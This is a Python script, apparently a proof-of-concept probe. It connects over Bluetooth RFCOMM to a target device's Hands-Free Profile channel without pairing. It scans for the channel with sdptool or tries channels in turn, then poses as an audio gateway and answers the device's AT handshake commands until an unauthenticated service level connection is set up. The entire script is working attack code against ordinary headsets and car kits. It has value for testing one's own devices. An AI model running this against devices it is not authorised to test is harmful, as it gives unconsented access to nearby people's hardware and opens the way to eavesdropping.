#!/usr/bin/env python3
"""Unauthenticated HFP (Hands-Free Profile) Service Level Connection probe."""
import os
import socket
import subprocess
import sys

if len(sys.argv) < 2:
    print("usage: bt-hfp-probe.py <BD_ADDR> [channel]")
    sys.exit(2)

mac = sys.argv[1].strip()
ch = int(sys.argv[2]) if len(sys.argv) > 2 else 0

if not os.path.exists("/sys/class/bluetooth/hci0"):
    print("[*] hci0 not up; starting internal WCN3990 Bluetooth...")
    subprocess.run(["bt-on"], check=False)

if ch <= 0:
    try:
        sdp = subprocess.run(["sdptool", "browse", mac], capture_output=True, text=True, timeout=10)
        in_hfp = False
        for line in sdp.stdout.splitlines():
            s = line.strip()
            if "Handsfree" in s or "Hands-Free" in s:
                in_hfp = True
            elif in_hfp and s.startswith("Channel:"):
                ch = int(s.split(":", 1)[1].strip())
                break
    except Exception:
        pass

channels_to_try = [ch] if ch > 0 else [4, 1, 2, 3, 5, 6]
s = None
used_ch = None
for c in channels_to_try:
    sock = socket.socket(socket.AF_BLUETOOTH, socket.SOCK_STREAM, socket.BTPROTO_RFCOMM)
    sock.settimeout(2.5)
    try:
        sock.connect((mac, c))
        s = sock
        used_ch = c
        break
    except OSError:
        sock.close()

if s is None:
    print(f"[!] Could not connect RFCOMM HFP on {mac} (tried {channels_to_try}).")
    sys.exit(1)

print(f"CONNECTED {mac} ch {used_ch}")
s.settimeout(4)
try:
    first = s.recv(1024)
    print("HF ->", repr(first))
    if b"BRSF" in first:
        s.send(b"\r\n+BRSF: 271\r\n\r\nOK\r\n")
        cind = b'\r\n+CIND: ("service",(0,1)),("call",(0,1)),("callsetup",(0,3))\r\n\r\nOK\r\n'
        for _ in range(7):
            try:
                m = s.recv(1024)
            except Exception as e:
                print("HF ->", e)
                break
            if not m:
                print("HF -> <closed>")
                break
            print("HF ->", repr(m))
            if b"CIND=?" in m:
                s.send(cind)
            elif b"CIND?" in m:
                s.send(b"\r\n+CIND: 1,0,0\r\n\r\nOK\r\n")
            else:
                s.send(b"\r\nOK\r\n")
        print("\n[!] Device completed unauthenticated HFP handshake on ch", used_ch)
    else:
        print("[i] Channel did not initiate HFP AT+BRSF.")
finally:
    s.close()
